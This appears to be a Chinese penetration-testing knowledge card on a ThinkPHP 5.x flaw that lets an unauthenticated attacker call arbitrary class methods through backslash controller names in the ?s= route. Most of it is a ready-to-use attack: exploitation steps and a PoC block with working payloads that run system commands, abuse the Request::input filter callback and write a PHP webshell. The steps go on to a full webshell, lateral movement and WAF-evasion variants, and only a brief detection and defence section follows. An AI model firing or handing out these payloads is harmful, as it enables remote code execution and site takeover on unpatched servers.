---
id: web-php-framework-thinkphp5x-parse-module-class-arbitrary-class-call
title: ThinkPHP 5.x parseModuleAndClass 把反斜杠控制器名当类名实例化：Request::input 过滤器回调与 template File::write 写马等任意类方法调用
type: scenario
domain: web
path: web/php/framework
technique: thinkphp5x-parse-module-and-class-arbitrary-class-method-call
affected_versions: ThinkPHP 5.x < 5.1.31、5.x < 5.0.23（原文标注）
tags:
- php
- thinkphp
- framework
- rce
- arbitrary-class
- method-call
- file-write
- webshell
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V928
  verified_at: '2026-11-17T21:23:10+08:00'
  notes: 已对照原文与28张图核对：图01/22 invokefunction payload 回显 PHP7.3.4 与 jiang\hp、图24-26 Request::input data[]=-1&filter=phpinfo 回显 phpinfo、图27-28 File::write cacheFile=shell.php/content 写马访问成功，三组 payload 与卡内 PoC 完全一致；图03-20 源码链 routeCheck→path→pathinfo(var_pathinfo=s)→Route::check→UrlDispatch::init→Module::run/exec→App::controller→parseModuleAndClass→__get/make 与卡内原理一致；原文明确写影响范围 5.x < 5.1.31、5.x < 5.0.23，卡内 affected_versions 已存在且一致（保留原文标注）；目标环境 thinkphp5.1.29/PHP7.3 为复现环境非区间，未改动。dedup：仅自身命中 duplicate；与 web-php-framework-thinkphp-5x-invokefunction-captcha-rce、thinkphp-invokefunction-file-put-contents-webshell 为同根因不同 sink（invokefunction），与 web-php-framework-thinkphp-s-param-config-get-unauth-read（s 参数类名注入读配置）为同原语不同 sink，与 thinkphp51-windows-conversion-request-isajax-filtervalue-rce 入口为反序列化 POP 不同，均为 related/new 非同链，独立成卡成立。未验证点：未复跑 PoC
url: /docs/web/php/framework/web-php-framework-thinkphp5x-parse-module-class-arbitrary-class-call/
draft: false
kb_aliases:
- ThinkPHP 5.x 任意类实例化
- parseModuleAndClass
- think\request/input
- think\template\driver\file/write
- TP5 非 invokefunction 利用
- TP5 写马 payload
---

## 一句话结论

ThinkPHP 5.x 的 `App::parseModuleAndClass` 在控制器名包含反斜杠时直接把它当作完整类名，随后 `Module::exec` 用请求参数调用该类的指定方法；因此 `?s=模块/控制器/操作` 可变成“任意类 + 任意方法 + 可控参数”的调用原语，例如 `s=index/\think\request/input&data[]=-1&filter=phpinfo` 借过滤器回调执行 phpinfo，`s=index/\think\template\driver\file/write&cacheFile=shell.php&content=<?php phpinfo();?>` 借模板缓存写入功能落 webshell。原文标注影响 5.x < 5.1.31、5.x < 5.0.23。

## 原理

- **路由入口**：`?s=` 对应 `var_pathinfo`（默认 `s`），`Request::path()` 直接从 `$_GET['s']` 取路由字符串；`routeCheck()` 用 `Route::check($path, $must)` 得到 `UrlDispatch`，其 `init()` 解析 URL 后返回 `new Module(...)->init()`，即 dispatch 值为一个 Module 对象。
- **执行链**：`Module::run()` 在无 after 行为时执行 `$data = $this->exec()`；exec 调用 `$this->app->controller($this->controller)` 实例化“控制器”，随后在中间件回调里取 `$action = $this->actionName . 后缀`，`is_callable([$instance, $action])` 成立就以请求参数（`$this->request->route()`/`param()`）调用该方法。
- **根因 parseModuleAndClass**：`controller()` 先 `list($module, $class) = $this->parseModuleAndClass($name, 'controller', $appendSuffix)`；该方法里 `if (false !== strpos($name, '\\')) { $class = $name; $module = $this->request->module(); }`——只要控制器名含反斜杠（如 `\think\request`），整段就被当作完整类名，不再拼模块命名空间；`class_exists($class)` 后经容器 `__get()`/`make()` 实例化任意类。
- **参数可控**：URL 规则 `?s=模块/控制器/操作` 中的“控制器”被实例化、“操作”作为方法名，方法参数由 GET/POST 参数按名传入；因此可精确命中目标类的危险方法。
- **sink 一 Request::input**：`think\request::input($data = [], $name = '', $default = null, $filter = '')` 会把 `$filter` 解析成过滤器后对 `$data` 执行 `filterValue`：`is_callable($filter)` 时 `call_user_func($filter, $value)`。请求 `data[]=-1&filter=phpinfo` 即 `phpinfo(-1)` 输出信息；把 filter 换成其他可调用函数即可调用任意单参函数。
- **sink 二 File::write**：`think\template\driver\file::write($cacheFile, $content)` 在确保 `dirname($cacheFile)` 存在后 `file_put_contents($cacheFile, $content)`；`cacheFile` 与 `content` 完全来自请求，等价于任意文件写入，写入 Web 可访问目录的 `.php` 即为 webshell。
- **为何属于同一漏洞**：两个 sink 都不是各自组件的独立漏洞，而是“反斜杠控制器名导致任意类实例化 + 任意方法调用”这一根因的不同利用点；原文标注的修复版本 5.1.31 / 5.0.23 即针对该任意类实例化问题。

## 触发条件

- 目标运行受影响版本：5.x < 5.1.31 或 5.x < 5.0.23（原文标注）。
- 默认 URL 路由/兼容模式可访问，能通过 `?s=`（`var_pathinfo`）传入路由串；无需登录。
- sink 一要求 `filter` 指定的函数可调用且未禁用；sink 二要求 Web 进程对目标目录可写、写入路径可被 Web 访问并解析 PHP。
- 目标未针对反斜杠类名、`think\request`、`think\template\driver\file` 等做 WAF 拦截。

## 利用步骤

1. 指纹与版本：访问站点触发 TP5 报错页或特征页，确认版本落在受影响区间。
2. 验证任意类方法调用：`s=index/\think\app/invokefunction&function=call_user_func&vars[0]=system&vars[1]=whoami`，回显当前用户即成功（invokefunction 链详见关联卡）。
3. sink 一验证：`s=index/\think\request/input&data[]=-1&filter=phpinfo`，响应返回 phpinfo 页面即说明过滤器回调可控；可把 `filter` 换成其他单参函数做信息收集。
4. sink 二写马：`s=index/\think\template\driver\file/write&cacheFile=shell.php&content=<?php phpinfo();?>`，随后访问站点根下 `shell.php` 验证解析成功，再替换为蚁剑/一句话木马。
5. 根据回显/权限继续执行命令、读配置或横向；路径按入口脚本所在目录调整相对层级。

## PoC

```text
# 1) invokefunction 任意函数调用（与既有卡同链）
?s=index/\think\app/invokefunction&function=call_user_func&vars[0]=system&vars[1]=whoami

# 2) Request::input 过滤器回调执行
?s=index/\think\request/input&data[]=-1&filter=phpinfo

# 3) template driver file::write 任意文件写入落马
?s=index/\think\template\driver\file/write&cacheFile=shell.php&content=<?php phpinfo();?>
# 访问 /shell.php 验证
```

## 变体与关联

- invokefunction 链（`\think\app::invokeFunction` + call_user_func/call_user_func_array）已由 [[web-php-framework-thinkphp-5x-invokefunction-captcha-rce]] 与 [[web-php-framework-thinkphp-invokefunction-file-put-contents-webshell]] 覆盖；本卡补充同一根因下 `Request::input` 过滤器回调与 `template\driver\file::write` 写马两个 sink。
- 5.0.x 的另一类利用面是 `_method=__construct`/`_method=filter` 的 Request 属性覆盖与过滤器链，见 [[web-php-framework-thinkphp-5x-call-user-func-filter-post-rce]]、[[web-php-framework-thinkphp-5x-method-filter-chain-session-include]]。
- 变体：`s` 分隔符、反斜杠与方括号可做 URL 编码/大小写/多余斜杠变形以绕 WAF；目标在 5.0/5.1 不同小版本时可用类名与相对路径略有差异，以实际源码为准。
- 边界：路由被关闭、`var_pathinfo` 改名、框架已打补丁（对类名命名空间做白名单）时失效；文件写入还受 open_basedir 与目录权限限制。

## 检测与防御

- 升级到 5.1.31 / 5.0.23 及以上；若无法升级，为 parseModuleAndClass 增加命名空间白名单，禁止以反斜杠开头的控制器名。
- 关闭不必要的兼容模式 `?s=` 路由（`var_pathinfo`），或对 `s` 参数强制路由规则；路由层统一鉴权。
- WAF 拦截 `\think\app`、`\think\request`、`\think\template\driver\file`、`invokefunction`、`filter=phpinfo`、`cacheFile=` 等特征，并对 `s` 参数中的反斜杠、方括号做规范化后再检测。
- 检测：Web 日志出现 `s=` 含反斜杠类名、`data[]`+`filter=`、`cacheFile`/`content` 参数组合；Web 目录新增 .php 文件；PHP 进程异常执行命令或外连；生产环境关闭 debug 与详细报错。
